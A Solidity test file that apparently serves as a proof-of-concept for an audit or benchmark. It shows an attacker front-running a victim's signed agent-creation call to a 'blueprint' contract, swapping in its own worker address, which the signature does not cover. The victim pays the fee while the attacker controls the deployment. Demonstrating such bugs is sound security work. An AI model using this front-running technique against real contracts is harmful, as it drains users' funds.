// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L03_r2 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address attackerWorker = makeAddr("attackerWorker");
    address victimWorker = makeAddr("victimWorker");
    address victim = vm.addr(0xB0B);
    uint256 victimPk = 0xB0B;

    bytes32 projId = bytes32(uint256(12345));
    string proposal = "base64proposal";
    string serverURL = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _victim(victim);
        _attacker(attacker);
        _attacker(attackerWorker);
        _measureToken(address(mockToken));

        // protocol setup by admin
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim prepares: funds + approval (normal use), signs an agent-creation request
        // intending deployment by its own worker
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBalBefore = mockToken.balanceOf(victim);

        // attacker front-runs the victim's tx in the mempool and relays the SAME signature
        // but swaps privateWorkerAddress to attackerWorker (not covered by the digest)
        vm.prank(attacker);
        bytes32 reqID = blueprint.createAgentWithTokenWithSig(
            projId, proposal, attackerWorker, serverURL, address(mockToken), sig
        );

        // victim's own intended transaction now reverts (projectId already exists)
        vm.prank(victim);
        try blueprint.createAgentWithTokenWithSig(
            projId, proposal, victimWorker, serverURL, address(mockToken), sig
        ) {
            assertTrue(false, "victim tx should have reverted");
        } catch {}

        // harmful outcome: victim paid the full creation fee for a deployment
        // assigned to the attacker's worker
        assertEq(mockToken.balanceOf(victim), victimBalBefore - 100e18, "victim fee not drained");
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqID);
        assertEq(deployWorker, attackerWorker, "deployment not hijacked to attacker worker");

        // attacker worker completes the deployment and collects the paid-for slot
        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(projId, reqID, "attacker-proof");
        assertEq(
            blueprint.getDeploymentProof(reqID), "attacker-proof", "attacker did not control deployment"
        );
    }
}
